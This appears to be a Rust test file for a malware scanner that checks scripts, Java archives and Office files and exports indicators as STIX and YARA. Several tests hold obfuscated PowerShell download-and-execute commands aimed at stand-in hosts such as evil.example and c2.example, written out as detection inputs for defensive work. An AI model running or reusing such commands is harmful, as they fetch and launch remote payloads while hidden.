use don::script_scan::{looks_like_script, scan};

#[test]
fn percent_encoded_layer_is_decoded_and_scanned() {
    let inner = "powershell -windowstyle hidden (New-Object Net.WebClient).DownloadFile('http://evil.example/a.exe','a.exe')";
    let enc: String = inner.bytes().map(|b| format!("%{:02x}", b)).collect();
    let page = format!("<html><script>document.write(unescape('{enc}'))</script></html>");
    let r = scan(page.as_bytes());
    let kinds: Vec<&str> = r.findings.iter().map(|f| f.kind.as_str()).collect();
    assert!(kinds.contains(&"DownloadFile") && kinds.contains(&"url"), "{kinds:?}");
    assert!(kinds.contains(&"decode-and-execute") || r.score >= 30);
    assert!(r.layers >= 2);
}

#[test]
fn powershell_enc_utf16_base64_is_decoded() {
    let cmd = "Invoke-WebRequest http://c2.example/x -OutFile x.exe";
    let u16: Vec<u8> = cmd.encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut b64 = String::new();
    for ch in u16.chunks(3) {
        let n = (ch[0] as u32) << 16 | (*ch.get(1).unwrap_or(&0) as u32) << 8 | *ch.get(2).unwrap_or(&0) as u32;
        for i in 0..4 { if i <= ch.len() { b64.push(T[((n >> (18 - 6 * i)) & 63) as usize] as char); } else { b64.push('='); } }
    }
    let r = scan(format!("powershell -nop -w hidden -enc {b64}").as_bytes());
    assert!(r.findings.iter().any(|f| f.kind == "url" && f.value.contains("c2.example")), "{:?}", r.findings);
}

#[test]
fn ordinary_text_is_clean_and_pe_is_not_a_script() {
    let r = scan(b"Shopping list: milk, eggs, bread. Call mom at 5pm.");
    assert_eq!(r.score, 0);
    assert!(!looks_like_script(b"MZ\x90\x00\x03\x00\x00\x00"));
    assert!(looks_like_script(b"echo hello\nping localhost\n"));
}

#[test]
fn java_scan_flags_mangled_suspicious_jar_and_not_benign() {
    use don::java_scan::{is_java, scan};
    let ben = std::fs::read("tests/fixtures/java-benign.jar").unwrap();
    assert!(is_java(&ben));
    let r = scan(&ben);
    assert!(r.score < 10 && r.findings.is_empty(), "{:?}", r.findings);
    let bad = std::fs::read("tests/fixtures/java-suspicious.jar").unwrap();
    let r = scan(&bad);
    let kinds: Vec<&str> = r.findings.iter().map(|f| f.kind.as_str()).collect();
    for k in ["name mangling (look-alike identifiers)", "dynamic code loading", "string encryption (garbled constants)", "embedded Windows executable", "class file with wrong extension", "exfiltration", "downloader shape", "string decryptor shape"] {
        assert!(kinds.contains(&k), "missing {k}: {kinds:?}");
    }
    assert!(r.score >= 80);
    assert!(r.iocs.iter().any(|(k, v)| k == "ip" && v == "10.9.8.7"));
    assert!(r.mitre.iter().any(|(i, _)| i == "T1620"));
}

#[test]
fn java_class_parser_and_confusable_names() {
    use don::java_scan::{is_confusable, parse_class};
    let c = parse_class(&std::fs::read("tests/fixtures/java-simple.class").unwrap()).unwrap();
    assert_eq!(c.name, "Tiny");
    assert!(c.calls.iter().any(|(o, m)| o == "java/lang/Runtime" && m == "exec"));
    for n in ["iiiii", "IIIII", "lllll", "IlIlI", "O0O0O"] { assert!(is_confusable(n), "{n}"); }
    for n in ["main", "run", "Item", "il"] { assert!(!is_confusable(n), "{n}"); }
    assert!(!don::java_scan::is_java(&[0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 2, 0, 0, 0, 1]));
}

#[test]
fn export_ioc_stix_and_yara() {
    let b = std::fs::read("tests/fixtures/java-suspicious.jar").unwrap();
    let s = don::export::collect(&b);
    assert_eq!(s.file_type, "java");
    assert!(s.urls.iter().any(|u| u.contains("c2.example.invalid")));
    let st = don::export::stix(&s);
    assert_eq!(st["type"], "bundle");
    assert!(st["objects"].as_array().unwrap().iter().any(|o| o["pattern"].as_str().unwrap().contains("ipv4-addr")));
    let y = don::export::yara(&b);
    assert!(y.contains("rule don_java_") && y.contains("condition:") && y.contains("c2.example.invalid"));
    let pe = std::fs::read("tests/fixtures/t64.exe").unwrap();
    let sp = don::export::collect(&pe);
    assert_eq!(sp.file_type, "pe");
    assert!(sp.md5.len() == 32 && sp.sha256.len() == 64);
    let yp = don::export::yara(&pe);
    assert!(yp.starts_with("//") && yp.contains("rule don_pe_"));
}

#[test]
fn script_mitre_mapping_and_ioc() {
    let t = b"powershell -w hidden -ep bypass -c (New-Object Net.WebClient).DownloadFile('http://x.example.invalid/a.exe','a.exe'); Start-Process a.exe";
    let r = don::script_scan::scan(t);
    let m = don::script_scan::mitre(&r);
    assert!(m.iter().any(|(i, _)| i == "T1105"), "{m:?}");
    assert!(m.iter().any(|(i, _)| i == "T1564.003"));
    let s = don::export::collect(t);
    assert_eq!(s.file_type, "script");
    assert!(s.urls.iter().any(|u| u.contains("x.example.invalid")));
}

#[test]
fn office_macro_template_and_rtf() {
    use don::office_scan::{is_office, scan, mitre};
    let m = std::fs::read("tests/fixtures/office-macro.docm").unwrap();
    assert!(is_office(&m));
    let r = scan(&m);
    let k: Vec<&str> = r.findings.iter().map(|f| f.kind.as_str()).collect();
    for want in ["VBA macros present", "auto-run macro", "PowerShell in macro", "remote template", "VBA source recovered"] { assert!(k.contains(&want), "{want} {k:?}"); }
    assert!(mitre(&r).iter().any(|(i, _)| i == "T1221"));
    let c = std::fs::read("tests/fixtures/office-clean.docx").unwrap();
    assert!(is_office(&c) && scan(&c).score == 0);
    let t = std::fs::read("tests/fixtures/office-equation.rtf").unwrap();
    assert!(is_office(&t) && scan(&t).findings.iter().any(|f| f.kind == "Equation Editor object"));
    assert!(!is_office(b"plain text"));
}
